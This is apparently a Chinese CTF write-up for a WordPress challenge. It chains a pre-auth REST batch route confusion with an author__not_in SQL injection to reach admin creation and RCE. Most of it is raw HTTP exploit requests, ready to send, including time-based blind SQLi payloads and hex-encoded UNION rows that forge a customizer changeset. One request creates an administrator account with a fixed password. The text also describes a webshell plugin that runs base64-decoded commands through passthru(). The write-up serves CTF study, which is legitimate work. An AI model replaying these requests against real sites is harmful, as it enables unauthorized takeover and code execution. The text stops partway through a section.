# ISCTF 2026 Web · 简单网站搭建 — WriteUp

> 题目：简单网站搭建 ｜ 出题人：light ｜ 难度：easy ｜ 分值 499 ｜ 54 队解出
> 目标：`http://110.42.47.164:32018/`
> Flag：`ISCTF{5e585de198f6ce4de76927c45df5056b}`

---

## 0x00 一句话结论

WordPress **6.9.4** 同时踩着 **CVE-2026-63030**（`/batch/v1` 嵌套批量请求的路由混淆，pre-auth）和 **CVE-2026-60137**（`WP_Query` 的 `author__not_in` SQL 注入）。两者串起来是完整的一条 **pre-auth → 只读注入 → 真实写库 → 伪造 changeset 提权 → 无凭据创建管理员 → 上传插件 → RCE** 的链。flag 在容器根目录的软链接 `/flag -> /tmp/flag`，`cat` 即得。

题面说"简单搭建"，给的也确实是一个没装任何插件、没改主题、没开注册的裸 WordPress——**它唯一的攻击面就是 WordPress 自己**。这也解释了为什么前期把目录、备份、弱口令、xmlrpc、oEmbed proxy、Abilities API 全试遍了都是死路：这道题的正确姿态不是"找后门"，而是"打核心洞"。

---

## 0x01 侦察：确认这是个什么站

首页、`/wp-json/`、`/wp-json/wp/v2/users` 三个请求就能定位全部关键信息。

站点特征：

| 项 | 值 |
|---|---|
| Web Server | `Apache/2.4.65 (Unix)` |
| PHP | `8.3.36` |
| WordPress | **6.9.4**（`<meta name="generator">` + `/wp-includes/js/wp-emoji-loader.min.js?ver=6.9.4`） |
| 主题 | `frontend-study`（`Frontend Study Journal` / `Author: ISCTF` / `Version: 1.3.0`） |
| 用户 | 仅 `admin`（id=1） |
| 文章 | 仅 2 篇公开：id=5 `css-basics`、id=4 `html-tags` |
| 插件 | 仅 `akismet`（PHP 全 403，静态资源可读） |
| 自定义 REST 命名空间 | **无**（127 条路由全属 `oembed/1.0`、`wp/v2`、`wp-site-health/v1`、`wp-block-editor/v1`、`wp-abilities/v1`，另加 `/` 和 `/batch/v1`） |

**`/batch/v1` 的 `namespace` 是空字符串**——它不属于任何命名空间，是 WordPress 核心自带的批量端点。这一点在后面成了整条链的入口。

同时收下的几条"这不是路"的证据：

- 主题目录用 130 词表枚举，只有 `index.php` / `header.php` / `footer.php` / `functions.php` / `single.php`（均 `HTTP/1.0 500`，因为缺 WP 上下文 fatal）+ `style.css`(200/6928) + `.htaccess`(403)。**没有任何自定义 PHP 文件**。
- `wp-config.php` 及其 15 种备份后缀、`.git/`、`.env`、各种 `backup.sql` / `www.zip`、`flag.php` / `flag.txt` —— 78 项全 404。
- `?s=` 搜索点做时间盲注：5 个 `SLEEP()` payload 耗时全在 0.406–0.732s（基线 0.421s），**不是注入点**。
- `/xmlrpc.php` 无论 `system.listMethods` 还是 `demo.sayHello`，恒 `403` + `parse error. not well formed`。
- `/wp-json/oembed/1.0/proxy` → 401；`/wp-json/wp-block-editor/v1/url-details` → 400（`esc_url_raw` 判非法）。SSRF 两条都不通。
- `admin-ajax.php` 51 个 action 只有 `heartbeat` 回 200，其余 50 个全 `400`/`0`（WP 标准 `wp_die(0)`）→ **无自定义 AJAX**。
- `wp-abilities/v1` 存在，`/abilities` 与 `/categories` 均 401；用 `/abilities/<name>/run` 的 401/404 差异当 oracle 穷举 100+ 个 ability 名，只有 `core/get-site-info` 存在，且要登录。**这条线当时以为值得深挖，事后看是红鲱鱼**。
- `/wp-login.php` 跑 29 个弱口令，全 `BADPWD`（用户存在、密码错、无速率限制）→ 密码不是弱口令。

到这一步，站上所有"应用层"的路都堵死了。**只剩 WordPress 核心一条路**。版本 6.9.4 是决定性线索。

---

## 0x02 漏洞定位：6.9.4 落在两个洞的交叉区

查 WordPress 6.9.x 的安全公告，6.9.4 同时受影响于：

**CVE-2026-63030** — REST API 批量端点路由混淆（CWE-436，WPScan 评分 9.8）
`serve_batch_request_v1()` 在处理嵌套 batch 时，用数组下标而不是路由键去取"当前请求上下文"。构造一个形如 `[POST 假路径, POST /wp/v2/posts (body 里再套一个 batch), POST /batch/v1]` 的三元素信封，内层 `requests` 派发时下标错位，**权限检查绑定到了错误的那一条**，于是内层的 GET 请求在没有认证的情况下被执行。

**CVE-2026-60137** — `WP_Query` 的 `author__not_in` SQL 注入（CWE-89）
`author_exclude` 参数在 item 路由（`/wp/v2/posts/<id>`）上绕过 schema 校验，值被直接拼进 `post_author NOT IN (%s)`。

两个洞单独看都不算致命（一个只跳鉴权，一个只能读库）。**但它们的方向刚好互补**：路由混淆让未认证请求走进 `WP_Query`，而 `WP_Query` 的注入点就在那儿等着。

净效果：

```
未认证 POST /batch/v1
  └─ 嵌套 batch 下标错位 → 跳过 cap 检查
       └─ 内层 GET 携带 author_exclude=0) OR (...)-- -
            └─ 拼进 post_author NOT IN (0) OR (...) -- -)
                 └─ 任意 SQL 表达式的真假 → SLEEP() → 时间盲注
```

---

## 0x03 入口验证：未认证看穿内层

先只验证"混淆是否成立"，不碰注入。

三元素信封：把 `///` 当第一元素（它一定 `parse_path_failed`），`/wp/v2/posts` 装第二个（body 里再套一层三元素 batch），`/batch/v1` 收尾。

看 `responses[1].body.responses[1]`——那是内层真正派发出来的 `GET /wp/v2/posts` 结果，两篇文章的完整 JSON 都在里面，`X-WP-Total: 2`。**全程没有带任何 Cookie / Nonce / Authorization。**

关键的三处错误也是证据：

- `responses[0]` 和 `responses[1].responses[0]` 都是 `parse_path_failed`——`///` 确实解析失败，但**没有中断整个 batch**，下标继续往前走。
- `responses[1].responses[2]` 是 `rest_invalid_handler` / "The handler for the route is invalid"——这是下标错位最直白的物证：第二条 `GET /wp/v2/posts` 拿到的 handler 不是 posts 的。
- `responses[2]` 是 `rest_batch_not_allowed`——`/batch/v1` 自己不支持再被批量调用。

响应码是 `207 Multi-Status` 而不是 `401`，这本身就已经说明鉴权没拦住。

---

## 0x04 把只读注入变成写库原语

拿到时间盲注后第一反应是直接 dump：`wp_options`、`wp_users`、`wp_usermeta`、`wp_postmeta`、`wp_comments`……把能读的全读了。

结论是**库里没有 flag**：

- `wp_options` 里 `option_value LIKE '%ISCTF%'` 假、`'%flag{%'` 假、`option_name='flag'` 假，`option_name LIKE '%flag%'` 只命中 `default_pingback_flag`。
- 不存在 `auth_key` / `secure_auth_key` / `logged_in_key` / `nonce_key` / `auth_salt` 这些 option → **密钥在 wp-config.php 常量里，伪造 cookie 这条路死了**。
- `wp_users` 仅 1 行，`user_pass` 是 60+ 字符的 `$wp$2y$10$...`（bcrypt），离线爆破不现实。
- `wp_usermeta` 全表值总长 < 200 字符 → **没有 `session_tokens`**，会话窃取这条路也是死的。
- `wp_postmeta` / `wp_comments` / `wp_commentmeta` / `wp_links` 全空。

所以 flag 一定在文件系统里，必须拿 RCE。

**这里有个次优解值得记一笔**：`LOAD_FILE()` 试了 `/etc/passwd`、`/flag`、`/tmp/flag`、`/proc/self/environ` 等 9 个路径，全假。MySQL 的 `FILE` 权限被收掉了，读写文件走 SQL 是死路。

那就只剩一条：**把只读注入升级成写原语**。方法不是 `INTO OUTFILE`（没权限），而是让 WordPress 自己去写——用一个"看起来是读、实际会触发写入"的代码路径。

`/wp/v2/widgets` 这个 create 路由会被混淆成 posts 查询，并且把 `per_page=-1&orderby=none` 原样透传给 `WP_Query`。伪行通过 `UNION ALL SELECT` 注入后，会被当成真实的 post 渲染出来；如果伪行的 `post_content` 里放 `[embed width="500" height="750"]URL[/embed]` 短代码，渲染时就会触发 `wp_oembed_get()`，**把 oEmbed 结果真实写进 `wp_posts`（`post_type=oembed_cache`）**。

也就是说：

```
只读 SQli → UNION 注入伪 post → [embed] 短代码渲染 → wp_oembed_get() → 真实 INSERT
```

先种 3 个 cache。每个 URL 都带一个固定 token 后缀（`?a1b2c3d4e5f60` / `1` / `2`），保证 `post_name = md5(url + EMBED_ATTR)` 可预测、可回查。

种完后用盲注把三条 cache 的 `ID` 读回来（`post_type=0x6f656d6265645f6361636865` 即 `oembed_cache`，`post_name=md5(...)`），得到 `[9, 10, 11]`。

---

## 0x05 伪造 changeset 提权，无凭据创建管理员

有了写原语，关键问题是：**怎么写出一行"能让 WordPress 替我提权"的记录？**

WordPress 的 Customizer 有个机制：`customize_changeset` 类型的 post 被 publish 时，`WP_Customize_Manager` 会遍历 changeset 里的 `settings`，按 `user_id` 反查用户并**以该用户的身份应用变更**。如果 changeset 的 `post_content` 是一段 JSON、里面写了 `"user_id": 1`，那么应用变更时用的就是 admin 的身份。

再把"重入"接上：

- 一行 `post_type=request`、`post_status=parse` 的伪 post，被 `WP::parse_request()` 当作"待重入的请求"。
- 它指向的 `inner` post 是一条 draft，通过 `post_parent` 回到 `cache`，形成闭环，让重入能稳定发生一次。
- 重入时，batch 里后续的 `POST /wp/v2/users` 就在这个**已被提权**的请求上下文里执行。

整条 7 行伪行的父子关系是个环：

```
trigger (publish, post_content = [embed]...[/embed])
   └── changeset (post_status=future, post_type=customize_changeset, user_id=1)
         └── outer (draft)
               └── cache (publish)
                     └── nav (publish, post_type=nav_menu_item)
                           └── parse (post_status=parse, post_type=request)
                                 └── inner (draft)
                                       └── 回到 trigger
```

伪行用 24 列定长格式拼（`id, post_author, post_date, post_date_gmt, post_content, post_title, post_excerpt, post_status, comment_status, ping_status, post_password, post_name, to_ping, pinged, post_modified, post_modified_gmt, post_content_filtered, post_parent, guid, menu_order, post_type, post_mime_type, comment_count`），所有字符串走 `0x...` hex 字面量，避免引号转义。

`POST /wp/v2/users` 发两次是刻意的：重入的时序不保证第一次就命中提权上下文，第二次覆盖。

创建出来的管理员是普通 REST 用户创建（`roles: ["administrator"]`），所以能直接登录。

---

## 0x06 落地上线：插件 → webshell → flag

拿到管理员账号后就是标准动作：

1. `GET /wp-login.php` 取 `wordpress_test_cookie`。
2. `POST /wp-login.php`（`log` / `pwd` / `wp-submit` / `redirect_to` / `testcookie`）→ 302 到 `/wp-admin/`。
3. `GET /wp-admin/users.php` 确认能看到 `w2s_a1b2c3d4e5f6` —— 这一句是"提权真的成功了"的硬证据。
4. `GET /wp-admin/plugin-install.php?tab=upload` 取 `_wpnonce`。
5. multipart `POST /wp-admin/update.php?action=upload-plugin` 上传 zip 插件。
6. `GET plugins.php?action=activate...` 激活。
7. `POST /?rest_route=/wp2shell/v1/<route>` 执行命令。

插件只做一件事：注册一个 `permission_callback => '__return_true'` 的 REST 路由，把 `c` 参数 base64 解码后 `passthru()`。带 `rm=1` 时自删——这个自清理能力很重要，因为目标环境反复掉线，留下的 shell 会变成垃圾。

---

## 0x07 环境还原：`/start.sh`

拿到 RCE 后读 `/start.sh`，整条部署逻辑就清楚了：

```sh
#!/bin/sh
echo $FLAG > /flag
export FLAG=flag{no_flag}
FLAG=flag{no_flag}
chown apache:apache /flag
chown -R apache:apache /var/www/localhost/htdocs
mariadb-install-db --user=mysql --group=mysql --datadir=/var/lib/mysql
mkdir /run/mysqld
chown mysql:mysql /run/mysqld
sed -i s/skip-networking//g /etc/my.cnf.d/mariadb-server.cnf
mariadbd-safe --nowatch
sleep 5
mariadb < /tmp/seed/db.sql
for key in AUTH_KEY SECURE_AUTH_KEY LOGGED_IN_KEY NONCE_KEY AUTH_SALT SECURE_AUTH_SALT LOGGED_IN_SALT NONCE_SALT; do
    salt="$(od -An -N32 -tx1 /dev/urandom | tr -d '[:space:]')"
    export "WP_${key}=${salt}"
done
php83 /tmp/seed/seed-site.php
rm -rf /tmp/seed
httpd -D FOREGROUND
```

三个值得注意的点：

1. **8 个 salt 是启动时随机生成的**（`od -An -N32 -tx1 /dev/urandom`）。这解释了为什么库里查不到 `auth_key` 之类的 option——它们在环境变量里，不在数据库里。所以"伪造登录 cookie"是彻底不可能的，**只能真拿 RCE**。
2. `echo $FLAG > /flag` 之后立刻 `FLAG=flag{no_flag}`，把环境变量覆盖掉了。所以哪怕拿到 `env`，看到的也是 `FLAG=flag{no_flag}`——**flag 只在文件里**。这也是为什么 SQL 注入到 `env` 没用。
3. `/flag` 指向 `/tmp/flag`，而 `/tmp/flag` 是 `-r-------- wpuser wpuser`——**只有 `wpuser`（uid=10001）能读**。Web 进程正好以 `wpuser` 跑，所以 webshell 读得到；如果是以 `apache` 或 `nobody` 跑，就得再想办法。

---

## 0x08 数据包全流程

以下每段都是可直接照发的原始 HTTP 报文（`\r\n` 换行，`Connection: close`，`Content-Length` 与实际字节数一致）。

踩坑提示：这个目标对连接频率敏感，连续请求会被 RST（`Connection reset by peer` / `Remote end closed connection without response`）。真实复现时每次请求之间留 500ms 以上，且每条请求开新连接。

### 0-1 指纹：首页

```http
GET / HTTP/1.1
Host: 110.42.47.164:32018
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 200 OK
Date: Thu, 19 Nov 2026 05:17:52 GMT
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Link: <http://110.42.47.164:32018/wp-json/>; rel="https://api.w.org/"
X-Content-Type-Options: nosniff
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

<!doctype html>
<html lang="zh-CN">
<head>
<meta charset="UTF-8">
<title>前端入门手记 &#8211; 一个简单搭建的网站</title>
...
<meta name="generator" content="WordPress 6.9.4" />
...
<form class="header-search" role="search" method="get" action="http://110.42.47.164:32018/">
    <input id="header-blog-search" type="search" name="s" ...>
</form>
...
<a class="post-row" href="http://110.42.47.164:32018/css-basics/">...</a>
<a class="post-row" href="http://110.42.47.164:32018/html-tags/">...</a>
```

### 0-2 指纹：REST 路由表

```http
GET /wp-json/ HTTP/1.1
Host: 110.42.47.164:32018
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 200 OK
Date: Thu, 19 Nov 2026 05:17:53 GMT
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Link: <http://110.42.47.164:32018/wp-json/>; rel="https://api.w.org/"
X-Content-Type-Options: nosniff
Access-Control-Expose-Headers: X-WP-Total, X-WP-TotalPages, Link
Access-Control-Allow-Headers: Authorization, X-WP-Nonce, Content-Disposition, Content-MD5, Content-Type
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"namespace":"","routes":{"/":{"namespace":"","methods":["GET"],"endpoints":[...]},
"/batch/v1":{"namespace":"","methods":["POST"],"endpoints":[{"methods":["POST"],
"args":{"validation":{"type":"string","enum":["require-all-validate","normal"],"default":"normal"},
"requests":{"type":"array","maxItems":25,"items":{"type":"object","properties":{
"method":{"type":"string","enum":["POST","PUT","PATCH","DELETE"]},
"path":{"type":"string"},"body":{"type":"object"},"headers":{"type":"object"}}}}}}]},
 ... 共 127 条路由，命名空间只有 oembed/1.0、wp/v2、wp-site-health/v1、wp-block-editor/v1、wp-abilities/v1，
 没有任何自定义插件路由 ...}
```

### 0-3 指纹：用户枚举

```http
GET /wp-json/wp/v2/users HTTP/1.1
Host: 110.42.47.164:32018
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-WP-Total: 1
X-WP-TotalPages: 1
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

[{"id":1,"name":"admin","url":"http://localhost:8080","description":"","link":"http://110.42.47.164:32018/author/admin/","slug":"admin","avatar_urls":{...}}]
```

### 1 无认证 batch 路由混淆探测

`responses[1]` 里嵌套的 `responses[1]` 是**真实的 /wp/v2/posts 结果**——未认证就能穿到内层派发。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 305

{"requests": [{"method": "POST", "path": "///"}, {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [{"method": "POST", "path": "///"}, {"method": "GET", "path": "/wp/v2/posts"}, {"method": "GET", "path": "/wp/v2/posts"}]}}, {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}
```

响应：

```http
HTTP/1.1 207 Multi-Status
Date: Thu, 19 Nov 2026 05:17:59 GMT
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Link: <http://110.42.47.164:32018/wp-json/>; rel="https://api.w.org/"
X-Content-Type-Options: nosniff
Access-Control-Expose-Headers: X-WP-Total, X-WP-TotalPages, Link
Access-Control-Allow-Headers: Authorization, X-WP-Nonce, Content-Disposition, Content-MD5, Content-Type
Allow: POST
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"responses":[
 {"body":{"code":"parse_path_failed","message":"Could not parse the path.","data":{"status":400}},"status":400,"headers":[]},
 {"body":{"responses":[
   {"body":{"code":"parse_path_failed","message":"Could not parse the path.","data":{"status":400}},"status":400,"headers":[]},
   {"body":[{"id":5,"slug":"css-basics","status":"publish","type":"post",
             "title":{"rendered":"CSS 入门：从选择器到页面布局"},
             "guid":{"rendered":"http://localhost:8080/css-basics"},"author":1, ...},
            {"id":4,"slug":"html-tags", ... ,"author":1, ...}],
    "status":200,"headers":{"X-WP-Total":"2","X-WP-TotalPages":"1"}},
   {"body":{"code":"rest_invalid_handler","message":"The handler for the route is invalid","data":{"status":500}},"status":500,"headers":[]}]},
  "status":207,"headers":[]},
 {"body":{"code":"rest_batch_not_allowed","message":"The requested route does not support batch requests.","data":{"status":400}},"status":400,"headers":[]}]}
```

### 2-1 盲注基线：SLEEP(0)

内层 `GET /wp/v2/users?author_exclude=0) OR (SELECT 1 FROM (SELECT SLEEP(0))x)-- -`。路由混淆使 `/wp/v2/users` 的 `author_exclude` 被交给 posts 的 `WP_Query`，拼成 `post_author NOT IN (0) OR (SELECT 1 FROM (SELECT SLEEP(0))x)-- -)`。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 485

{"requests": [{"method": "POST", "path": "/v2/categories", "body": {"name": "x"}}, {"method": "POST", "path": "///", "body": {"name": "x"}}, {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [{"method": "POST", "path": "///"}, {"method": "GET", "path": "/wp/v2/users?author_exclude=0%29%20OR%20%28SELECT%201%20FROM%20%28SELECT%20SLEEP%280%29%29x%29--%20-"}, {"method": "GET", "path": "/wp/v2/posts"}]}}, {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}
```

### 2-2 盲注基线：SLEEP(4)

实测耗时 0.30s ↔ 4.32s，两个基线差 4s → 时间盲注成立。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 485

{"requests": [{"method": "POST", "path": "/v2/categories", "body": {"name": "x"}}, {"method": "POST", "path": "///", "body": {"name": "x"}}, {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [{"method": "POST", "path": "///"}, {"method": "GET", "path": "/wp/v2/users?author_exclude=0%29%20OR%20%28SELECT%201%20FROM%20%28SELECT%20SLEEP%284%29%29x%29--%20-"}, {"method": "GET", "path": "/wp/v2/posts"}]}}, {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}
```

### 2-3 布尔 oracle：取表前缀

把 `IF(cond,SLEEP(0.6),0)` 当比较器，二分出长度/字符。表前缀读出 `wp_`。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 774

{"requests": [{"method": "POST", "path": "/v2/categories", "body": {"name": "x"}}, {"method": "POST", "path": "///", "body": {"name": "x"}}, {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [{"method": "POST", "path": "///"}, {"method": "GET", "path": "/wp/v2/users?author_exclude=0%29%20OR%20%28SELECT%201%20FROM%20%28SELECT%20IF%28%28CHAR_LENGTH%28COALESCE%28%28SELECT%20TABLE_NAME%20FROM%20INFORMATION_SCHEMA.TABLES%20WHERE%20TABLE_SCHEMA%3DDATABASE%28%29%20AND%20RIGHT%28TABLE_NAME%2C6%29%3D0x5f706f737473%20ORDER%20BY%20CHAR_LENGTH%28TABLE_NAME%29%2CTABLE_NAME%20LIMIT%201%29%2C%27%27%29%29%3E%3D6%29%2CSLEEP%280.6%29%2C0%29%29x%29--%20-"}, {"method": "GET", "path": "/wp/v2/posts"}]}}, {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}
```

### 3 只读注入 → 真实写库：种 3 个 oEmbed cache

`/wp/v2/widgets` 这个 create 路由把 `per_page=-1&orderby=none` 透传给 `WP_Query`，`UNION ALL SELECT` 的伪行先被解析成 post，再由 `[embed]` 短代码触发 `wp_oembed_get()`，把 `oembed_cache` 真实写进数据库——**读注入被升级成写原语**。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 1282

{"requests": [{"method": "POST", "path": "http://:"}, {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [{"method": "GET", "path": "http://:"}, {"method": "GET", "path": "/wp/v2/widgets?author_exclude=1%29+AND+1%3D0+UNION+ALL+SELECT+0%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x5b656d6265642077696474683d2235303022206865696768743d22373530225d687474703a2f2f3131302e34322e34372e3136343a33323031382f6373732d6261736963732f3f613162326333643465356636305b2f656d6265645d5b656d6265642077696474683d2235303022206865696768743d22373530225d687474703a2f2f3131302e34322e34372e3136343a33323031382f6373732d6261736963732f3f613162326333643465356636315b2f656d6265645d5b656d6265642077696474683d2235303022206865696768743d22373530225d687474703a2f2f3131302e34322e34372e3136343a33323031382f6373732d6261736963732f3f613162326333643465356636325b2f656d6265645d%2C0x73656564%2C%27%27%2C0x7075626c697368%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x73656564%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C0%2C%27%27%2C0%2C0x706f7374%2C%27%27%2C0+--+-&per_page=-1&orderby=none&context=view"}, {"method": "GET", "path": "/wp/v2/posts"}]}}, {"method": "POST", "path": "/batch/v1"}]}
```

响应：

```http
HTTP/1.1 207 Multi-Status
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Allow: POST
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"responses":[...{"body":{"responses":[...,{"body":[{...},{"id":9,"post_type":"oembed_cache"},...],"status":200},...]}...]}
```

### 4 伪造 changeset 提权 + 重入 parse_request，无凭据创建管理员

7 条伪行的父子关系构成一个环：`trigger`(publish) → `changeset`(post_status=future, post_type=customize_changeset, 内容是带 `user_id=1` 的 nav_menu_item 变更集) → `cache` → `nav`(nav_menu_item) → `parse`(post_type=request) → `inner` → 回到 `trigger`。内层的 `POST /wp/v2/users` 被派发两次，**每次都命中已被提权的请求上下文**，于是管理员创建成功。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 4425

{"requests": [{"method": "POST", "path": "http://:"}, {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [{"method": "GET", "path": "http://:"}, {"method": "GET", "path": "/wp/v2/widgets?author_exclude=1%29+AND+1%3D0+UNION+ALL+SELECT+0%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x5b656d6265642077696474683d2235303022206865696768743d22373530225d687474703a2f2f3131302e34322e34372e3136343a33323031382f6373732d6261736963732f3f613162326333643465356636315b2f656d6265645d%2C0x74726967676572%2C%27%27%2C0x7075626c697368%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x74726967676572%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C0%2C%27%27%2C0%2C0x706f7374%2C%27%27%2C0+UNION+ALL+SELECT+9%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x7b226e61765f6d656e755f6974656d5b313830303030303034335d223a7b2276616c7565223a7b226f626a6563745f6964223a302c226f626a656374223a22222c226d656e755f6974656d5f706172656e74223a302c22706f736974696f6e223a302c2274797065223a22637573746f6d222c227469746c65223a2270726f6f66222c2275726c223a2268747470733a2f2f6769746875622e636f6d2f64696e6f736e2f7770327368656c6c2d6c6162222c22746172676574223a22222c22617474725f7469746c65223a22222c226465736372697074696f6e223a2270726f6f66222c22636c6173736573223a22222c2278666e223a22222c22737461747573223a227075626c697368222c226e61765f6d656e755f7465726d5f6964223a302c225f696e76616c6964223a66616c73657d2c2274797065223a226e61765f6d656e755f6974656d222c22757365725f6964223a317d7d%2C0x6368616e6765736574%2C%27%27%2C0x667574757265%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x35663263386131652d396433622d346337652d386132312d376236643465306631633933%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C1800000042%2C%27%27%2C0%2C0x637573746f6d697a655f6368616e6765736574%2C%27%27%2C0+UNION+ALL+SELECT+1800000042%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x6f75746572%2C0x6f75746572%2C%27%27%2C0x6472616674%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x6f75746572%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C9%2C%27%27%2C0%2C0x706f7374%2C%27%27%2C0+UNION+ALL+SELECT+10%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C0x6361636865%2C%27%27%2C0x7075626c697368%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x6361636865%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C9%2C%27%27%2C0%2C0x706f7374%2C%27%27%2C0+UNION+ALL+SELECT+1800000043%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x6e6176%2C0x6e6176%2C%27%27%2C0x7075626c697368%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x6e6176%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C11%2C%27%27%2C0%2C0x6e61765f6d656e755f6974656d%2C%27%27%2C0+UNION+ALL+SELECT+11%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x7061727365%2C0x7061727365%2C%27%27%2C0x7061727365%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x7061727365%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C1800000044%2C%27%27%2C0%2C0x72657175657374%2C%27%27%2C0+UNION+ALL+SELECT+1800000044%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x696e6e6572%2C0x696e6e6572%2C%27%27%2C0x6472616674%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x696e6e6572%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C11%2C%27%27%2C0%2C0x706f7374%2C%27%27%2C0+--+-&per_page=-1&orderby=none&context=view"}, {"method": "GET", "path": "/wp/v2/posts"}, {"method": "POST", "path": "/wp/v2/users", "body": {"username": "w2s_a1b2c3d4e5f6", "email": "w2s_a1b2c3d4e5f6@wp2shell.local", "password": "W2s!Kq7nZ2pXvR4tLm9WbYc", "roles": ["administrator"]}}, {"method": "POST", "path": "/wp/v2/users", "body": {"username": "w2s_a1b2c3d4e5f6", "email": "w2s_a1b2c3d4e5f6@wp2shell.local", "password": "W2s!Kq7nZ2pXvR4tLm9WbYc", "roles": ["administrator"]}}]}}, {"method": "POST", "path": "/batch/v1"}]}
```

响应：

```http
HTTP/1.1 207 Multi-Status
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Allow: POST
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"responses":[...]}
```

**被写进 changeset 的那段内容**（hex 编码前的明文）：

```json
